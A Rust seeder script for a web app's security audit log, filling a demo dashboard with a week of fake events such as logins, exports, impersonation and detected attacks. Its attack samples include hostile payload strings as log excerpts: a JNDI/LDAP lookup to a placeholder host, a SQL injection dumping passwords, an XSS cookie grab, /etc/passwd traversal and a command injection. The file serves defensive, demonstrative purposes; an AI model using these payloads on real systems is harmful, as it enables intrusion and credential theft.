use laravel::db::seeder;
use laravel::model::create;
use laravel::time::{Dates, ToSpan};
use serde_json::{Value, json};

use crate::models::{SecurityEvent, SecurityEventKind, User};

const BROWSER: &str =
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36";
const SCANNER: &str = "python-requests/2.32";
const CURL: &str = "curl/8.5.0";
const SQLMAP: &str = "sqlmap/1.8.4#stable (https://sqlmap.org)";
const JNDI: &str = "${jndi:ldap://192.0.2.66/a}";

struct Sample<'a> {
    event: SecurityEventKind,
    actor: Option<&'a User>,
    target: Option<&'a User>,
    subject: Option<String>,
    ip: &'static str,
    user_agent: &'static str,
    hours_ago: i64,
    metadata: Value,
    request: Option<Request<'a>>,
}

struct Request<'a> {
    method: &'static str,
    route: Option<&'static str>,
    impersonator: Option<&'a User>,
}

impl Request<'_> {
    /// Same shape the recorder stores, so the event sheet shows complete demo data.
    fn context(&self) -> Value {
        let mut context = json!({
            "request_id": laravel::str::uuid().simple().to_string(),
            "method": self.method,
        });

        if let Some(route) = self.route {
            context["route"] = json!(route);
        }

        if let Some(impersonator) = self.impersonator {
            context["impersonator"] = json!({ "id": impersonator.id, "email": &impersonator.email });
        }

        context
    }
}

fn http<'a>(method: &'static str, route: &'static str) -> Option<Request<'a>> {
    Some(Request {
        method,
        route: Some(route),
        impersonator: None,
    })
}

/// For events recorded without a matched route: signature matches and 404 scans.
fn unrouted<'a>(method: &'static str) -> Option<Request<'a>> {
    Some(Request {
        method,
        route: None,
        impersonator: None,
    })
}

fn impersonated<'a>(method: &'static str, route: &'static str, impersonator: &'a User) -> Option<Request<'a>> {
    Some(Request {
        method,
        route: Some(route),
        impersonator: Some(impersonator),
    })
}

/// Standalone seeder so tests and `db:seed --seeder=security_events` can create the demo audit trail.
#[seeder(without_events)]
pub async fn security_events() -> laravel::Result<()> {
    let admin = User::first_where(User::email.eq("admin@example.com")).await?;
    let member = User::first_where(User::email.eq("test@example.com")).await?;

    if let (Some(admin), Some(member)) = (admin, member) {
        seed_demo_events(&admin, &member).await?;
    }

    Ok(())
}

/// Seeds a week of demo audit events covering every severity. Skipped when events already exist.
pub async fn seed_demo_events(admin: &User, member: &User) -> laravel::Result<()> {
    if SecurityEvent::query().count().await? > 0 {
        return Ok(());
    }

    let mut samples = vec![
        Sample {
            event: SecurityEventKind::SecuritySeverityChanged,
            actor: Some(admin),
            target: None,
            subject: Some("security_event_severities".to_owned()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 1,
            metadata: json!({ "changes": [{ "event": "auth.login_failed", "from": "warning", "to": "high" }] }),
            request: http("PUT", "/security/severities"),
        },
        login_success(admin, "203.0.113.10", 2),
        Sample {
            event: SecurityEventKind::ExportRequested,
            actor: Some(admin),
            target: None,
            subject: Some("users".to_owned()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 3,
            metadata: json!({ "export_id": "demo-export-1", "table": "users", "filters": {} }),
            request: http("GET", "/users/export"),
        },
        Sample {
            event: SecurityEventKind::ExportCompleted,
            actor: Some(admin),
            target: None,
            subject: Some("users".to_owned()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 3,
            metadata: json!({
                "export_id": "demo-export-1",
                "table": "users",
                "row_count": 2,
                "columns": ["id", "name", "email", "created_at"],
                "filters": {},
            }),
            request: http("GET", "/users/export"),
        },
        login_success(member, "203.0.113.24", 5),
        Sample {
            event: SecurityEventKind::AuthRateLimited,
            actor: None,
            target: None,
            subject: Some("admin@example.com".to_owned()),
            ip: "198.51.100.77",
            user_agent: SCANNER,
            hours_ago: 6,
            metadata: json!({ "email": "admin@example.com" }),
            request: http("POST", "/login"),
        },
        Sample {
            event: SecurityEventKind::ExportDenied,
            actor: Some(member),
            target: None,
            subject: Some("users".to_owned()),
            ip: "203.0.113.24",
            user_agent: BROWSER,
            hours_ago: 10,
            metadata: json!({ "table": "users", "reason": "Forbidden" }),
            request: http("GET", "/users/export"),
        },
        Sample {
            event: SecurityEventKind::ImpersonationStarted,
            actor: Some(admin),
            target: Some(member),
            subject: Some(member.email.clone()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 13,
            metadata: json!({ "impersonator_email": &admin.email, "target_email": &member.email }),
            request: http("POST", "/users/{user}/impersonate"),
        },
        Sample {
            event: SecurityEventKind::AuthPasswordChanged,
            actor: Some(member),
            target: None,
            subject: Some(member.email.clone()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 12,
            metadata: json!({}),
            request: impersonated("PUT", "/settings/password", admin),
        },
        Sample {
            event: SecurityEventKind::ImpersonationStopped,
            actor: Some(admin),
            target: Some(member),
            subject: Some(member.email.clone()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 11,
            metadata: json!({ "impersonator_email": &admin.email, "target_email": &member.email }),
            request: impersonated("DELETE", "/impersonation", admin),
        },
        Sample {
            event: SecurityEventKind::ImportCompleted,
            actor: Some(admin),
            target: None,
            subject: Some("posts".to_owned()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 20,
            metadata: json!({ "table": "posts", "total_rows": 12, "imported_count": 10, "failed_count": 2 }),
            request: http("POST", "/posts/import"),
        },
        Sample {
            event: SecurityEventKind::RoleAssigned,
            actor: Some(admin),
            target: Some(member),
            subject: Some(member.email.clone()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 26,
            metadata: json!({ "previous_roles": [], "roles": ["member"] }),
            request: http("PUT", "/users/{user}/roles"),
        },
        Sample {
            event: SecurityEventKind::RolePermissionsChanged,
            actor: Some(admin),
            target: None,
            subject: Some("editor".to_owned()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 28,
            metadata: json!({
                "previous_permissions": ["roles.view"],
                "permissions": ["roles.view", "posts.manage"],
            }),
            request: http("PATCH", "/roles/{role}"),
        },
        Sample {
            event: SecurityEventKind::UserCreated,
            actor: Some(admin),
            target: Some(member),
            subject: Some(member.email.clone()),
            ip: "203.0.113.10",
            user_agent: BROWSER,
            hours_ago: 72,
            metadata: json!({}),
            request: http("POST", "/users"),
        },
    ];

    for (method, route, hours_ago) in [
        ("GET", "/security", 8),
        ("GET", "/roles", 30),
        ("GET", "/users/export", 50),
    ] {
        samples.push(Sample {
            event: SecurityEventKind::AuthzDenied,
            actor: Some(member),
            target: None,
            subject: Some(format!("{method} {route}")),
            ip: "203.0.113.24",
            user_agent: BROWSER,
            hours_ago,
            metadata: json!({ "reason": "Forbidden" }),
            request: http(method, route),
        });
    }

    samples.extend(attack_samples(admin));

    for attempt in 0..5 {
        samples.push(Sample {
            event: SecurityEventKind::AuthLoginFailed,
            actor: None,
            target: None,
            subject: Some("admin@example.com".to_owned()),
            ip: "198.51.100.77",
            user_agent: SCANNER,
            hours_ago: 7 + attempt / 3,
            metadata: json!({ "email": "admin@example.com" }),
            request: http("POST", "/login"),
        });
    }

    for day in 1..=5 {
        samples.push(login_success(
            if day % 2 == 0 { member } else { admin },
            "203.0.113.10",
            24 * day + 4,
        ));
    }

    for sample in samples {
        create!(SecurityEvent {
            event: sample.event.as_str(),
            severity: sample.event.default_severity().as_str(),
            user_id: sample.actor.map(|user| user.id),
            target_user_id: sample.target.map(|user| user.id),
            subject: sample.subject,
            ip: Some(sample.ip.to_owned()),
            user_agent: Some(sample.user_agent.to_owned()),
            metadata: sample.metadata,
            context: sample.request.as_ref().map(Request::context),
            created_at: laravel::now().minus(sample.hours_ago.hours()).timestamp(),
        })
        .await?;
    }

    Ok(())
}

fn login_success<'a>(user: &'a User, ip: &'static str, hours_ago: i64) -> Sample<'a> {
    Sample {
        event: SecurityEventKind::AuthLoginSucceeded,
        actor: Some(user),
        target: None,
        subject: Some(user.email.clone()),
        ip,
        user_agent: BROWSER,
        hours_ago,
        metadata: json!({}),
        request: http("POST", "/login"),
    }
}

/// One demo event per attack kind, from documentation IP ranges.
fn attack_samples(admin: &User) -> Vec<Sample<'_>> {
    vec![
        signature(
            SecurityEventKind::AttackProbe,
            "198.51.100.23",
            CURL,
            2,
            "path",
            "/.env",
            "/.env",
        ),
        Sample {
            event: SecurityEventKind::AttackScan,
            actor: None,
            target: None,
            subject: Some("198.51.100.23".to_owned()),
            ip: "198.51.100.23",
            user_agent: CURL,
            hours_ago: 2,
            metadata: json!({ "not_found_count": 21, "window_minutes": 5 }),
            request: unrouted("GET"),
        },
        signature(
            SecurityEventKind::AttackSqli,
            "198.51.100.45",
            BROWSER,
            4,
            "query",
            "1%27%20union%20select%20email%2Cpassword%20from%20users--",
            "/posts",
        ),
        signature(
            SecurityEventKind::AttackXss,
            "198.51.100.45",
            BROWSER,
            4,
            "query",
            "%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
            "/posts",
        ),
        signature(
            SecurityEventKind::AttackPathTraversal,
            "192.0.2.14",
            CURL,
            8,
            "query",
            "..%2F..%2F..%2Fetc%2Fpasswd",
            "/users/export",
        ),
        signature(
            SecurityEventKind::AttackCommandInjection,
            "192.0.2.14",
            CURL,
            8,
            "query",
            "127.0.0.1%3B%20id",
            "/posts",
        ),
        signature(
            SecurityEventKind::AttackTemplateInjection,
            "192.0.2.66",
            JNDI,
            9,
            "user_agent",
            JNDI,
            "/login",
        ),
        signature(
            SecurityEventKind::AttackScanner,
            "192.0.2.80",
            SQLMAP,
            11,
            "user_agent",
            SQLMAP,
            "/",
        ),
        Sample {
            event: SecurityEventKind::AttackCredentialStuffing,
            actor: None,
            target: None,
            subject: Some("198.51.100.77".to_owned()),
            ip: "198.51.100.77",
            user_agent: SCANNER,
            hours_ago: 7,
            metadata: json!({ "distinct_emails": 11, "window_minutes": 10 }),
            request: http("POST", "/login"),
        },
        Sample {
            event: SecurityEventKind::AttackMaliciousUpload,
            actor: Some(admin),
            target: None,
            subject: Some("users".to_owned()),
            ip: "192.0.2.201",
            user_agent: BROWSER,
            hours_ago: 15,
            metadata: json!({
                "table": "users",
                "filename": "users.csv",
                "size": 1824,
                "signature": "php_tag",
                "note": "Demo data: an administrator account being misused",
            }),
            request: http("POST", "/users/import"),
        },
    ]
}

/// A request signature match. `detect_attacks` records before routing, so there is no route.
fn signature<'a>(
    event: SecurityEventKind,
    ip: &'static str,
    user_agent: &'static str,
    hours_ago: i64,
    location: &'static str,
    excerpt: &'static str,
    path: &'static str,
) -> Sample<'a> {
    Sample {
        event,
        actor: None,
        target: None,
        subject: Some(path.to_owned()),
        ip,
        user_agent,
        hours_ago,
        metadata: json!({
            "rule": event.as_str(),
            "matches": [event.as_str()],
            "location": location,
            "excerpt": excerpt,
        }),
        request: unrouted("GET"),
    }
}
